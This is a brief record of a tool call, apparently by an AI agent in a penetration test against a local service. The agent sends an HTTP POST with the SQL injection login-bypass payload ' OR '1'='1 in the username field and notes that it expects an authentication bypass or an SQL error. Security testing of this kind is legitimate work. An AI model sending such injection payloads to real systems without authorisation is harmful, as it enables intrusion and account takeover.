# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 用POST方法提交username字段万能密码payload，预期可能获得认证通过响应或SQL错误","directly_call_identifier":"post_sqli_username_first_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=' OR '1'='1\u0026password=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32784/index.php"}}
```

